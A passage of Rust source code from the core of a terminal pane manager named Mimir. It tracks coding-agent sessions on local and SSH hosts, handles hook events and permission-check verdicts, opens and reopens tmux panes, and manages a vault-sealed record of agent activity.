    /// question is asked all the time, and on a host only by the user's
    /// wish. The host that is asked is the one the core has for the
    /// profile now, so a pane that was opened before the profile changed
    /// is asked about where the profile leads today or not at all.
    /// Nothing here makes a connection.
    fn agent_questions(&self) -> Vec<agent::OnHost> {
        let mut panes: Vec<PaneId> = self.panes.keys().copied().collect();
        panes.sort_unstable();
        let mut here = Vec::new();
        let mut there: HashMap<&str, Vec<agent::Asked>> = HashMap::new();
        for pane in panes {
            // A pane without a first process Mimir could ask for is not
            // asked about.
            let Some((_, root)) = self.agent_root(pane) else {
                continue;
            };
            let known = self.agent_states.get(&pane).cloned();
            // What the hooks said, on this machine or on an SSH host, as
            // it stands now.
            let hooked = self.hooked_now(pane);
            let asked = match self.pane_hosts.get(&pane) {
                Some(host) => there.entry(host.profile_id()).or_default(),
                None => &mut here,
            };
            asked.push(agent::Asked {
                pane,
                root,
                known,
                hooked,
            });
        }
        let mut hosts = Vec::new();
        if !here.is_empty() {
            hosts.push(agent::OnHost {
                host: Arc::clone(&self.host),
                panes: here,
            });
        }
        for (profile, panes) in there {
            // None of its panes can be asked about: there is nothing to
            // ask.
            if panes.is_empty() {
                continue;
            }
            let wanted = self
                .ssh_hosts
                .get(profile)
                .filter(|(made_from, _)| made_from.agent_host)
                .filter(|_| !self.agents_unwanted.contains(profile));
            if let Some((_, host)) = wanted {
                hosts.push(agent::OnHost {
                    host: Arc::clone(host) as Arc<dyn Host>,
                    panes,
                });
            }
        }
        hosts
    }

    /// Whose load is asked: this machine for all of its panes, if it has
    /// any, and each SSH host for its panes, on the same terms as the
    /// question about the agents ([`Self::agent_questions`]): only if the
    /// profile of that host says so and the user did not decline it, and
    /// the host the core has for the profile now. Nothing here makes a
    /// connection. Unlike the agents, a pane needs no first process: the
    /// load is the host's.
    fn load_questions(&self) -> Vec<crate::host_load::LoadOf> {
        let mut panes: Vec<PaneId> = self.panes.keys().copied().collect();
        panes.sort_unstable();
        let mut here = Vec::new();
        let mut there: HashMap<&str, Vec<PaneId>> = HashMap::new();
        for pane in panes {
            match self.pane_hosts.get(&pane) {
                Some(host) => there.entry(host.profile_id()).or_default().push(pane),
                None => here.push(pane),
            }
        }
        let mut hosts = Vec::new();
        if !here.is_empty() {
            hosts.push(crate::host_load::LoadOf {
                host: Arc::clone(&self.host),
                panes: here,
            });
        }
        for (profile, panes) in there {
            let wanted = self
                .ssh_hosts
                .get(profile)
                .filter(|(made_from, _)| made_from.agent_host)
                .filter(|_| !self.agents_unwanted.contains(profile));
            if let Some((_, host)) = wanted {
                hosts.push(crate::host_load::LoadOf {
                    host: Arc::clone(host) as Arc<dyn Host>,
                    panes,
                });
            }
        }
        hosts
    }

    /// Takes in what a round over the agents of all panes found: answers
    /// everybody who waited for it, and keeps the state of each session it
    /// read for the next round.
    ///
    /// What hooks told stays until something says it is over
    /// ([`hooks::keep_while_told`]): a host that did not answer in time
    /// takes nothing away. The agent of a pane on such a host is listed as
    /// the answer before listed it, with what its hooks tell now
    /// ([`hooks::told_agent`]), so that the window does not show it as gone
    /// while the host is slow. Without hook state such a pane is left out,
    /// as before: half an answer would show it as if no agent ran there.
    fn agents_found(&mut self, found: Option<agent::Round>) {
        let askers = self.agent_askers.take().unwrap_or_default();
        let Some(agent::Round {
            found,
            unanswered,
            answered,
            without_hand,
        }) = found
        else {
            // The round died. Nothing is known, and nothing stays
            // remembered from before it of the session files. What hooks
            // told stays: nothing said that it is over.
            self.agent_states.clear();
            for reply in askers {
                let _ = reply.send(error(
                    ErrorCode::Unavailable,
                    "the look at the agents did not come to an end",
                ));
            }
            return;
        };
        self.hands_looked_at(&answered, &without_hand);
        // A pane that was closed while the round ran is neither listed nor
        // remembered.
        let mut found: Vec<agent::InPane> = found
            .into_iter()
            .filter(|one| self.panes.contains_key(&one.agent.pane))
            .collect();
        found.sort_by_key(|one| one.agent.pane);
        // The hook state of a pane belongs to the agent process the round
        // found there; that of another process goes.
        self.round_found(&mut found);
        // What is remembered is what this round read and nothing from
        // before it: an agent that ended, a session that is not the newest
        // any more and a host that did not answer leave nothing behind.
        self.agent_states = found
            .iter()
            .filter_map(|one| Some((one.agent.pane, one.remembered.clone()?)))
            .collect();
        let mut unanswered: HashSet<PaneId> = unanswered
            .into_iter()
            .filter(|pane| self.panes.contains_key(pane))
            .collect();
        // An answer that found no agent says nothing of a hook state that
        // began after its question was asked: such a pane counts as not
        // answered about, and is listed by what its hooks say.
        unanswered.extend(self.answered_too_early(&found, &answered));
        let mut agents: Vec<PaneAgent> = found.into_iter().map(|one| one.agent).collect();
        let mut kept: Vec<PaneId> = unanswered.iter().copied().collect();
        kept.sort_unstable();
        agents.extend(
            kept.into_iter()
                .filter_map(|pane| self.listed_from_hooks(pane)),
        );
        agents.sort_by_key(|agent| agent.pane);
        // What hooks said of an agent that is gone goes with it; what they
        // said of one on a host that did not answer stays.
        hooks::keep_while_told(&mut self.hook_states, &agents, &unanswered);
        self.last_agents = agents
            .iter()
            .map(|agent| (agent.pane, agent.clone()))
            .collect();
        for reply in askers {
            let _ = reply.send(Response::Agents {
                agents: agents.clone(),
            });
        }
    }

    /// Opens a pane for a session of this machine that the last run kept
    /// and that may be gone (`docs/SPEC.md`, "Lokale Panes nach einem
    /// Neustart des Rechners"). What is checked here is checked before the
    /// host is asked: only a name of Mimir's making, no pane shows it, a
    /// directory only as a plain absolute path. The host says away from
    /// the core whether the session is there and whether the directory is;
    /// the core then opens the pane as `OpenPane` would, at home if the
    /// directory is gone.
    fn reopen_pane(
        &mut self,
        session: String,
        directory: Option<String>,
        columns: u16,
        rows: u16,
        isolated: bool,
        reply: oneshot::Sender<Response>,
    ) {
        if let Err(response) = check_size(columns, rows) {
            let _ = reply.send(response);
            return;
        }
        if pane_session_number(&session).is_none() {
            let _ = reply.send(error(
                ErrorCode::Invalid,
                "this is no session of Mimir's making on this machine; nothing was opened",
            ));
            return;
        }
        if self.sessions.values().any(|shown| *shown == session) {
            let _ = reply.send(error(
                ErrorCode::Invalid,
                "a pane shows this session already; nothing was opened",
            ));
            return;
        }
        // What the last run kept is data from the disk.
        if directory
            .as_deref()
            .is_some_and(|directory| crate::host::directory_text(directory.as_bytes()).is_none())
        {
            let _ = reply.send(error(
                ErrorCode::Invalid,
                "the directory is no absolute path Mimir takes; nothing was opened",
            ));
            return;
        }
        let host = Arc::clone(&self.host);
        let back = self.back.clone();
        // Where a mark could concern the session, tmux is asked as well
        // what it shows under the name (`State::asks_tmux_first`).
        let asks = self.asks_tmux_first(Some(session.as_str()));
        let marks = self.isolated_panes.clone();
        tokio::spawn(async move {
            // tmux says "none" also when it does not answer: a session that
            // is there after all is shown as it is, and is not new.
            let anew = !host.sessions().await.contains(&session);
            let shown = if asks {
                closed::seen(&*host, &marks, &session).await
            } else {
                closed::Seen::unasked()
            };
            let (directory, at_home) = match directory {
                Some(directory) => {
                    let asked = host.is_directory(&directory);
                    match tokio::time::timeout(start::DIRECTORY_PATIENCE, asked).await {
                        // A directory that does not answer is none a
                        // program could start in either: at home, as for
                        // one that is gone.
                        Ok(Some(false)) | Err(_) => (None, true),
                        // Where the host cannot tell, the directory is
                        // tried as it is.
                        Ok(Some(true) | None) => (Some(directory), false),
                    }
                }
                None => (None, false),
            };
            // A core that has stopped answers nothing: the reply goes with
            // the message, and the client hears that.
            if let Some(back) = back.upgrade() {
                let _ = back
                    .send(Envelope::Reopen {
                        session,
                        directory,
                        anew,
                        at_home,
                        shown,
                        columns,
                        rows,
                        isolated,
                        reply,
                    })
                    .await;
            }
        });
    }

    /// A pane on this machine, as the user asks for one.
    fn open_here(
        &mut self,
        command: Option<Vec<String>>,
        directory: Option<String>,
        session: Option<String>,
        columns: u16,
        rows: u16,
        reply: oneshot::Sender<Response>,
    ) {
        // A session whose isolation stood, or any session while one
        // of this machine is marked with what tells it from every
        // other: tmux is asked first what it shows under the name.
        if self.asks_tmux_first(session.as_deref()) {
            if let Some(session) = session {
                self.open_marked(command, directory, session, (columns, rows), reply);
            }
            return;
        }
        // Closed by the name alone, with no question to anybody.
        if let Some(session) = &session {
            self.enters_here(session, closed::Seen::unasked());
        }
        self.open_pane(
            command, directory, session, columns, rows, false, None, reply,
        );
    }

    /// `isolated`: a shell that starts in the pane keeps its history in no
    /// file ([`SessionSpec::isolated`]). `reopened`: the pane takes up a
    /// session again, and whether that session is new and at home, for the
    /// answer.
    ///
    /// The program is started away from this task ([`start`]): what is
    /// checked here is checked before anything starts, and the pane is
    /// adopted in [`State::pane_started`] when the start has come back.
    #[allow(clippy::too_many_arguments)]
    fn open_pane(
        &mut self,
        command: Option<Vec<String>>,
        directory: Option<String>,
        session: Option<String>,
        columns: u16,
        rows: u16,
        isolated: bool,
        reopened: Option<(bool, bool)>,
        reply: oneshot::Sender<Response>,
    ) {
        // What was set for this pane goes with its start: other panes are
        // opened on this task before it is there.
        let entering = self.taken_entering();
        let asked = self.may_open(command.as_ref(), session.as_deref(), columns, rows);
        if let Err(response) = asked {
            let _ = reply.send(response);
            return;
        }
        let spec = SessionSpec {
            session: session.clone(),
            command,
            directory: directory.map(PathBuf::from),
            size: PtySize { columns, rows },
            scrollback: self.options.scrollback,
            isolated,
        };
        // The mark of the pane, new for every pane, and the socket of the
        // hooks: by them a hook of an agent in the pane reaches the core.
        // Without the random source of the system the pane opens without
        // either, and hooks in it are taken only by its processes.
        let mark = PaneMark::new();
        // A start that names a session is never ended by Mimir when it
        // becomes no pane: the session may have been there before.
        let named = session.is_some();
        let host = Arc::clone(&self.host);
        let hooks = mark.clone().map(|mark| PaneHooks {
            mark,
            socket: self.hook_socket.clone(),
        });
        // Isolated or not: every pane gets the same (`docs/SPEC.md`,
        // "Laufzeit eines Panes").
        let wanted = self.runtimes.wanted(session.as_deref());
        let open: start::Open = Box::new(move || host.open_in(spec, hooks.as_ref(), wanted));
        let after: start::After = Box::new(
            move |state: &mut State,
                  opened: Result<Session, HostError>,
                  arrived: Option<entered::Arrived>| {
                state.enters_after_start(session.as_deref(), entering, arrived);
                let started = state.pane_started(opened, session, mark, columns, rows, reopened);
                state.not_entering();
                // Which question stood in a session of before nobody knows,
                // whoever asked for the pane and however.
                if let Response::PaneOpened { pane } | Response::PaneReopened { pane, .. } =
                    &started
                {
                    let ran = arrived.is_some_and(|arrived| arrived.came.may_have_run_before());
                    state.came_back(*pane, ran);
                }
                if let (
                    Response::PaneOpened { pane } | Response::PaneReopened { pane, .. },
                    Some(made),
                ) = (&started, arrived.and_then(|arrived| arrived.came.made()))
                {
                    state.pane_made.insert(*pane, made);
                }
                started
            },
        );
        let look = named.then(|| entered::Look {
            host: Arc::clone(&self.host),
            panes: self.isolated_panes.clone(),
        });
        self.starter.start(named, look, open, after, reply);
    }

    /// What is asked of a new pane on this machine before its program
    /// starts.
    fn may_open(
        &self,
        command: Option<&Vec<String>>,
        session: Option<&str>,
        columns: u16,
        rows: u16,
    ) -> Result<(), Response> {
        check_size(columns, rows)?;
        if command.is_some_and(Vec::is_empty) {
            return Err(error(ErrorCode::Invalid, "the command is empty"));
        }
        self.session_free(session)
    }

    /// Two panes on one session would fight over its size.
    fn session_free(&self, session: Option<&str>) -> Result<(), Response> {
        let Some(session) = session else {
            return Ok(());
        };
        match self.sessions.iter().find(|(_, name)| *name == session) {
            Some((pane, _)) => Err(error(
                ErrorCode::Invalid,
                format!("pane {pane} shows the session {session} already"),
            )),
            None => Ok(()),
        }
    }

    /// The program of a new pane on this machine has started, or has not:
    /// the pane is adopted, and the request answered. On the core's task,
    /// by the message of [`start`].
    fn pane_started(
        &mut self,
        opened: Result<Session, HostError>,
        session: Option<String>,
        mark: Option<PaneMark>,
        columns: u16,
        rows: u16,
        reopened: Option<(bool, bool)>,
    ) -> Response {
        let opened = match opened {
            Ok(opened) => opened,
            Err(HostError::Spawn(message)) => return error(ErrorCode::Spawn, message),
            Err(HostError::NoBox(why)) => return self.no_box(why),
            Err(refused) => return error(ErrorCode::Invalid, refused.to_string()),
        };
        // Asked again: while this program was starting, another request
        // may have got the same session a pane. The session is that
        // pane's; this one only lets go of it.
        if let Err(taken) = self.session_free(session.as_deref()) {
            opened.leave();
            return taken;
        }
        // A pane on this machine never lets its program write to the
        // clipboard.
        let runs_in = opened.runs_in();
        let pane = self.adopt(opened, columns, rows, false);
        self.runtimes.started(pane, runs_in);
        if let Some(session) = session {
            self.sessions.insert(pane, session);
        }
        self.note_runtime(pane);
        if let Some(mark) = mark {
            self.local_marks.insert(pane, mark);
        }
        match reopened {
            Some((anew, at_home)) => {
                // A session that ran already may hold half a typed line:
                // known before anybody hears of the pane.
                self.typed_into.existed_before(pane, !anew);
                Response::PaneReopened {
                    pane,
                    anew,
                    at_home,
                }
            }
            None => Response::PaneOpened { pane },
        }
    }

    /// The panes a line of a hook with this mark may be for: if the mark is
    /// one of a pane of this run, that pane alone (and none if it is on an
    /// SSH host); else every pane on this machine. Each with where its
    /// first process is found, while it has one.
    fn hook_candidates(&self, mark: &PaneMark) -> hooks::Candidates {
        let claimed = self
            .local_marks
            .iter()
            .chain(&self.adopted_marks)
            .chain(&self.pane_marks)
            .find(|(_, known)| *known == mark)
            .map(|(pane, _)| *pane);
        let mut here: Vec<PaneId> = self
            .panes
            .keys()
            .copied()
            .filter(|pane| !self.pane_hosts.contains_key(pane))
            .filter(|pane| claimed.is_none_or(|claimed| claimed == *pane))
            .collect();
        here.sort_unstable();
        let panes: Vec<(PaneId, agent::Root)> = here
            .into_iter()
            .filter_map(|pane| Some((pane, self.root_here(pane)?)))
            .collect();
        hooks::Candidates {
            host: Arc::clone(&self.host),
            claimed,
            claimed_here: claimed.is_some_and(|pane| !self.pane_hosts.contains_key(&pane)),
            panes,
        }
    }

    /// Takes an event of a hook that was proven for a pane on this machine.
    /// A pane that was closed meanwhile, or that is not on this machine,
    /// takes nothing.
    fn hook_event(
        &mut self,
        pane: PaneId,
        mark: PaneMark,
        event: &AgentEvent,
        at_ms: u64,
        sender: Option<ProcessId>,
    ) {
        if !self.panes.contains_key(&pane) || self.pane_hosts.contains_key(&pane) {
            return;
        }
        if self.local_marks.get(&pane) != Some(&mark) {
            self.adopted_marks.insert(pane, mark);
        }
        let was_open = self.permission_is_open(pane);
        let before = self.hook_states.remove(&pane);
        let was_kept = HookState::was_kept(before.as_ref(), event);
        let home = self.options.home.as_deref();
        let number = sender.map(|sender| sender.number);
        if let Some(kept) = hooks::apply_from(before, event, at_ms, home, number) {
            self.hook_states.insert(pane, kept);
        }
        self.check_asked_over(
            pane,
            event,
            Before {
                was_kept,
                was_open,
                sender,
            },
        );
    }

    /// The level of the record for panes of this site: the setting of this
    /// machine, or the level of the profile of the host as the host was
    /// told it. A host the core does not know records nothing.
    fn record_level(&self, site: &RecordSite) -> RecordLevel {
        match site {
            RecordSite::Local => self.record_local.get().level,
            RecordSite::Host(profile) => self
                .ssh_hosts
                .get(profile)
                .map_or(RecordLevel::Off, |(_, host)| host.record_wanted()),
        }
    }

    /// Keeps an entry of the record of a pane, away from the core, within
    /// the rate of a pane. `None` (a level that keeps nothing of it) and
    /// what is beyond the rate are counted as dropped.
    fn keep_record(&mut self, pane: PaneId, entry: Option<RecordEntry>, at_ms: u64) {
        let Some(store) = self.record_store.clone() else {
            return;
        };
        let Some(entry) = entry else {
            self.record_dropped += 1;
            return;
        };
        let now = std::time::Instant::now();
        self.say_too_many(now);
        if !self.record_rate.take(pane.0, now) {
            self.record_dropped += 1;
            self.record_too_many.refused(&entry, now);
            return;
        }
        self.record_line.push(move || {
            // What cannot be written is lost, and the agent goes on. The
            // store counts it, and the page "Verlauf" says how many.
            let _ = store.append(&entry, at_ms);
        });
    }

    /// Has the record say how many entries of a pane came too fast, once there
    /// is room again (`crate::record::too_many`).
    fn say_too_many(&mut self, now: std::time::Instant) {
        let Some(store) = &self.record_store else {
            return;
        };
        for missed in self.record_too_many.due(now) {
            let store = Arc::clone(store);
            let at_ms = crate::record_clock::now_ms();
            self.record_line
                .push(move || store.too_many(&missed, at_ms));
        }
    }

    /// Seals (`seal`) or removes the record of before the seal: only on
    /// the owner's word, and only once the log knows of it.
    fn plain_record_request(
        &mut self,
        seal: bool,
        store: Option<Arc<RecordStore>>,
        reply: oneshot::Sender<Response>,
    ) {
        let (Some(store), Some(log)) = (store, self.core_log.log()) else {
            let _ = reply.send(error(
                ErrorCode::Unavailable,
                "there is no record, or the log cannot be written: nothing was changed",
            ));
            return;
        };
        let intent = Intent::new(if seal {
            UsersChange::RecordPlainSealed
        } else {
            UsersChange::RecordPlainRemoved
        });
        let vault = self.vault.clone();
        let (local, dropped) = (self.record_local.get(), self.record_dropped);
        tokio::spawn(async move {
            let blocking_store = store.clone();
            let done = tokio::task::spawn_blocking(move || {
                // Asked before the log, so that the log does not say that
                // something was done that cannot be: sealing needs the
                // open vault, both need a vault at all.
                let open = vault
                    .as_deref()
                    .is_some_and(|vault| vault.state() == VaultState::Unlocked);
                if !blocking_store.is_sealed() {
                    return Err((
                        ErrorCode::Unavailable,
                        record::RecordError::NoVault.to_string(),
                    ));
                }
                if seal && !open {
                    return Err((ErrorCode::Locked, record::RecordError::Locked.to_string()));
                }
                let now = crate::hook_server::now_ms();
                let done = intent.carry_out(&*log, || {
                    if seal {
                        blocking_store.seal_plain(now)
                    } else {
                        blocking_store.remove_plain()
                    }
                });
                done.map_err(|_| {
                    (
                        ErrorCode::Unavailable,
                        "the log cannot be written: nothing was changed".to_owned(),
                    )
                })?
                .map_err(|failure| (record_code(&failure), failure.to_string()))
            })
            .await;
            let response = match done {
                Ok(Ok(_)) => Response::RecordStatus {
                    status: Box::new(record_status(Some(store), local, dropped).await),
                },
                Ok(Err((code, failure))) => error(code, failure),
                Err(_) => error(ErrorCode::Unavailable, "the record could not be changed"),
            };
            let _ = reply.send(response);
        });
    }

    /// The answers about the record of the agents.
    fn record_request(&mut self, request: Request, reply: oneshot::Sender<Response>) {
        let store = self.record_store.clone();
        match request {
            Request::ReadRecord {
                scope,
                most,
                for_client,
            } => {
                let Some(store) = store else {
                    let _ = reply.send(Response::Record {
                        entries: Vec::new(),
                        complete: true,
                        damaged: 0,
                        other: 0,
                    });
                    return;
                };
                if for_client && !matches!(scope, RecordScope::Pane { .. }) {
                    let _ = reply.send(error(ErrorCode::Invalid, "a client reads one pane"));
                    return;
                }
                // While there is a vault the record opens only with it: a
                // locked one is said as such (`ErrorCode::Locked`), to the
                // window and to a client, never as an empty record.
                tokio::spawn(async move {
                    let now = crate::hook_server::now_ms();
                    let read = tokio::task::spawn_blocking(move || match (&scope, for_client) {
                        (RecordScope::Pane { pane }, true) => {
                            store.read_for_client(pane.0, now, most as usize)
                        }
                        _ => store.read(&scope, now, most as usize),
                    })
                    .await;
                    let response = match read {
                        Ok(Ok(read)) => Response::Record {
                            entries: read.entries,
                            complete: read.complete,
                            // A file that does not open is counted with
                            // the lines that do not.
                            damaged: read.damaged.saturating_add(read.unopened),
                            other: read.other,
                        },
                        Ok(Err(failure)) if record::needs_the_vault(&failure) => {
                            error(ErrorCode::Locked, failure.to_string())
                        }
                        Ok(Err(failure)) => error(ErrorCode::Unavailable, failure.to_string()),
                        Err(_) => error(ErrorCode::Unavailable, "the record could not be read"),
                    };
                    let _ = reply.send(response);
                });
            }
            Request::DeleteRecord { scope } => {
                let (Some(store), Some(log)) = (store, self.core_log.log()) else {
                    let _ = reply.send(error(
                        ErrorCode::Unavailable,
                        "there is no record, or the log cannot be written: nothing was deleted",
                    ));
                    return;
                };
                let (pane, profile) = match &scope {
                    RecordScope::Pane { pane } => (Some(pane.0), None),
                    RecordScope::Host { profile } => (None, profile.clone()),
                    RecordScope::All {} => (None, None),
                };
                if profile
                    .as_deref()
                    .is_some_and(|id| !record::is_profile_id(id))
                {
                    let _ = reply.send(error(ErrorCode::Invalid, "the profile is no id"));
                    return;
                }
                let intent = Intent::new(UsersChange::RecordDeleted)
                    .of_pane(pane)
                    .of_profile(profile);
                let vault = self.vault.clone();
                tokio::spawn(async move {
                    let deleted = tokio::task::spawn_blocking(move || {
                        // Which sealed files are a pane's or a host's only
                        // the open vault can tell (all of them need no
                        // key): asked before the log, so that the log does
                        // not say what could not be done.
                        // Not open is locked here, also a vault seen in
                        // this run and gone now: the record is sealed then
                        // and its key is not to be had.
                        let open = vault
                            .as_deref()
                            .is_some_and(|vault| vault.state() == VaultState::Unlocked);
                        if !open && store.is_sealed() && !matches!(scope, RecordScope::All {}) {
                            return Err((
                                ErrorCode::Locked,
                                record::RecordError::Locked.to_string(),
                            ));
                        }
                        // Nothing goes that the log does not know of.
                        intent
                            .carry_out(&*log, || store.delete(&scope))
                            .map_err(|_| {
                                (
                                    ErrorCode::Unavailable,
                                    "the log cannot be written: nothing was deleted".to_owned(),
                                )
                            })?
                            .map_err(|failure| (record_code(&failure), failure.to_string()))
                    })
                    .await;
                    let response = match deleted {
                        Ok(Ok(files)) => Response::RecordDeleted { files },
                        Ok(Err((code, failure))) => error(code, failure),
                        Err(_) => error(ErrorCode::Unavailable, "the record could not be deleted"),
                    };
                    let _ = reply.send(response);
                });
            }
            Request::SealRecord {
                pane,
                isolated,
                how,
            } => {
                // In a run whose place for the entries cannot be used, a
                // pane that came back from before stays isolated: nothing
                // of before can be read (`IsolatedPanes::may_lift`).
                if !isolated && !self.isolated_panes.may_lift(pane.0) {
                    let _ = reply.send(error(
                        ErrorCode::Unavailable,
                        "the data directory cannot be used: a pane that came back from before \
                         this run stays isolated until it can",
                    ));
                    return;
                }
                self.pane_isolated(pane, isolated);
                // As the record, so the scrollback: nothing up to the
                // moment the isolation is lifted is a client's to read.
                if !isolated {
                    if let Some(handle) = self.panes.get(&pane) {
                        handle.close_to_clients();
                    }
                }
                // Which pane runs isolated is written down, for the
                // session it is held in (`crate::isolated_panes`): from
                // this moment on in memory, and on the disk before the
                // window hears "done".
                let noted = self.note_isolation(pane, isolated.then_some(how));
                let not_written = || {
                    error(
                        ErrorCode::Unavailable,
                        "the entry of the isolated pane could not be written",
                    )
                };
                let Some(store) = store else {
                    tokio::spawn(async move {
                        let written = noted.written().await;
                        let _ = reply.send(if written {
                            Response::Done
                        } else {
                            not_written()
                        });
                    });
                    return;
                };
                // In the order the user changed it, behind the entries from
                // before: of two changes the later mark is the last one. The
                // time is taken here, and never earlier than an entry that
                // was taken before.
                let now = crate::record_clock::now_ms();
                let (after, done) = oneshot::channel();
                self.record_line.push(move || {
                    let written = noted.write();
                    let sealed = store.seal(pane.0, isolated, now);
                    let _ = after.send((noted, written, sealed));
                });
                tokio::spawn(async move {
                    let response = match done.await {
                        Ok((noted, true, Ok(()))) => {
                            if noted.session_written().await {
                                Response::Done
                            } else {
                                not_written()
                            }
                        }
                        Ok((_, false, Ok(()))) => not_written(),
                        Ok((_, _, Err(failure))) => {
                            error(ErrorCode::Unavailable, failure.to_string())
                        }
                        Err(_) => error(ErrorCode::Unavailable, "the seal could not be written"),
                    };
                    let _ = reply.send(response);
                });
            }
            Request::RecordStatus {} => {
                let (local, dropped) = (self.record_local.get(), self.record_dropped);
                tokio::spawn(async move {
                    let status = record_status(store, local, dropped).await;
                    let _ = reply.send(Response::RecordStatus {
                        status: Box::new(status),
                    });
                });
            }
            Request::SealPlainRecord {} => self.plain_record_request(true, store, reply),
            Request::RemovePlainRecord {} => self.plain_record_request(false, store, reply),
            Request::SetLocalRecordLevel { level } => {
                // A rare action of the user's: two small writes, the log
                // first, then the entry; the level counts only once both
                // are on disk.
                let (Some(data), Some(log)) = (self.data_store.clone(), self.core_log.log()) else {
                    let _ = reply.send(error(
                        ErrorCode::Unavailable,
                        "there is no place for the setting, or the log cannot be written",
                    ));
                    return;
                };
                let intent = Intent::new(match level {
                    RecordLevel::Off => UsersChange::RecordLocalOff,
                    RecordLevel::Actions => UsersChange::RecordLocalActions,
                    RecordLevel::Prompts => UsersChange::RecordLocalPrompts,
                });
                // Sealed as the user's word, now or at the next opening of
                // the vault in this run (`crate::record_level`).
                let seals = self.profiles.seals().clone();
                use crate::record_level::NotChosen;
                let known = self.record_local.get().level;
                let chosen = intent.carry_out(&*log, || {
                    crate::record_level::choose(&data, &seals, known, level)
                });
                let Ok(chosen) = chosen else {
                    let _ = reply.send(error(
                        ErrorCode::Unavailable,
                        "the log cannot be written: the level stays as it was",
                    ));
                    return;
                };
                if let Err(why) = chosen {
                    let message = match why {
                        NotChosen::LessElsewhere => {
                            self.record_local.after_opening(Some(&*data), &seals);
                            "another window chose to record less meanwhile, and that holds here \
                             now: choose once more"
                                .to_owned()
                        }
                        NotChosen::NotAlone => {
                            "another program holds the data just now: choose once more".to_owned()
                        }
                        NotChosen::NotKept(failure) => failure.to_string(),
                    };
                    let _ = reply.send(error(ErrorCode::Unavailable, message));
                    return;
                }
                self.record_local.chosen(level);
                let (local, dropped) = (self.record_local.get(), self.record_dropped);
                tokio::spawn(async move {
                    let status = record_status(store, local, dropped).await;
                    let _ = reply.send(Response::RecordStatus {
                        status: Box::new(status),
                    });
                });
            }
            _ => {
                let _ = reply.send(error(ErrorCode::Invalid, "not a request about the record"));
            }
        }
    }

    /// What the checking hook decided for the agent of a pane: counted, and
    /// whether Claude Code asks its user because of it now. With the mode
    /// the agent runs in, if it said one; the answer is that mode where it
    /// is another than before.
    fn checked(
        &mut self,
        pane: PaneId,
        verdict: Verdict,
        mode: Option<PermissionMode>,
        about: &About,
    ) -> Option<PermissionMode> {
        if !self.panes.contains_key(&pane) {
            return None;
        }
        // For the dialog that may follow: whose question it is
        // ([`State::own_question_heard`]).
        self.check_heard(pane);
        self.last_word_is_awaited(pane, verdict.decision == Decision::Ask, about);
        let counts = self
            .check_counts
            .entry(pane)
            .or_insert_with(|| agent_state::no_checks(pane));
        let begins = mode.filter(|_| counts.permission_mode != mode);
        counts.permission_mode = mode;
        match verdict.decision {
            Decision::Deny => {
                counts.denied = counts.denied.saturating_add(1);
                counts.rule = Some(verdict.rule.to_owned());
            }
            Decision::Ask => {
                counts.asked = counts.asked.saturating_add(1);
                counts.asking = Some(verdict.rule.to_owned());
                self.own_question_comes(pane);
            }
            // A call that runs beside one the user is asked about says
            // nothing about that question, whether it is let be or denied:
            // events end it ([`State::own_question_heard`]).
            Decision::None => {}
        }
        begins
    }

    /// What an event of a pane says of the question the checking hook made
    /// Claude Code ask.
    fn check_asked_over(&mut self, pane: PaneId, event: &AgentEvent, before: Before) {
        self.own_question_heard(pane, event, before);
        // What was heard may end a question that also stands in the window,
        // or show that its dialog stands now (`terminal_key`).
        self.terminal_questions_heard(pane);
        // The next session may run in another mode.
        if event.kind == AgentEventKind::SessionEnded {
            if let Some(counts) = self.check_counts.get_mut(&pane) {
                counts.permission_mode = None;
            }
        }
    }

    /// The host of a profile that a pane of this run has reached: only over
    /// its connection is a host asked anything about its hooks.
    fn host_of(&self, profile: &str) -> Result<Arc<SshHost>, Response> {
        self.ssh_hosts
            .get(profile)
            .map(|(_, host)| Arc::clone(host))
            .ok_or_else(|| {
                error(
                    ErrorCode::Unavailable,
                    "no pane of this run has reached the host of this profile",
                )
            })
    }

    /// The user's yes to the last plan for the hooks of a host, by its
    /// token. Another token, or no plan, is refused: the plan has to be made
    /// (and shown) again.
    fn apply_host_hooks(&mut self, profile: String, token: &str, reply: oneshot::Sender<Response>) {
        let fits = self
            .host_plans
            .get(&profile)
            .is_some_and(|planned| planned.plan.token == token);
        // A plan is carried out once: it goes with the yes.
        let planned = match self.host_plans.remove(&profile) {
            Some(planned) if fits => planned,
            kept => {
                // Another plan than the last one shown leaves that one as
                // it is.
                if let Some(planned) = kept {
                    self.host_plans.insert(profile, planned);
                }
                let _ = reply.send(error(
                    ErrorCode::Invalid,
                    "this is not the plan that was shown last for this host: nothing was written",
                ));
                return;
            }
        };
        let host = match self.host_of(&profile) {
            Ok(host) => host,
            Err(refused) => {
                let _ = reply.send(refused);
                return;
            }
        };
        let Some(log) = self
            .hook_serving
            .as_ref()
            .map(|serving| Arc::clone(&serving.log))
        else {
            let _ = reply.send(error(
                ErrorCode::Unavailable,
                "this run has no log for hooks: nothing was written",
            ));
            return;
        };
        let profiles = self.profiles.clone();
        tokio::spawn(async move {
            let done = carry_out(&host, &profiles, &log, planned).await;
            let _ = reply.send(done);
        });
    }

    /// Whether a pane is one of the host of this profile with exactly this
    /// mark.
    fn on_host_with(&self, pane: PaneId, profile: &str, mark: &PaneMark) -> bool {
        self.panes.contains_key(&pane)
            && self.pane_marks.get(&pane) == Some(mark)
            && self
                .pane_hosts
                .get(&pane)
                .is_some_and(|host| host.profile_id() == profile)
    }

    /// The pane a line of a hook on the host of this profile is for: the
    /// one pane of that host with exactly this mark. None for a mark no
    /// pane of that host has (also one of a pane of another host or of this
    /// machine), and none if two had it.
    fn remote_pane(&self, profile: &str, mark: &PaneMark) -> Option<PaneId> {
        let mut found = self
            .pane_marks
            .keys()
            .copied()
            .filter(|pane| self.on_host_with(*pane, profile, mark));
        let one = found.next()?;
        found.next().is_none().then_some(one)
    }

    /// Takes an event of a hook on the host of this profile for a pane of
    /// that host. A pane that was closed meanwhile, or that has another
    /// host or another mark by now, takes nothing.
    fn remote_hook_event(
        &mut self,
        profile: &str,
        pane: PaneId,
        mark: &PaneMark,
        event: &AgentEvent,
        at_ms: u64,
    ) {
        if !self.on_host_with(pane, profile, mark) {
            return;
        }
        let was_open = self.permission_is_open(pane);
        let before = self.hook_states.remove(&pane).filter(HookState::is_remote);
        let was_kept = HookState::was_kept(before.as_ref(), event);
        if let Some(kept) = hooks::apply_remote(before, event, at_ms) {
            self.hook_states.insert(pane, kept);
        }
        self.lost_lines_healed(pane, event);
        self.check_asked_over(
            pane,
            event,
            Before {
                was_kept,
                was_open,
                sender: None,
            },
        );
    }

    /// A pane on a host entered a session that was there already, and the
    /// session has this mark: from now on the pane is known by it, if no
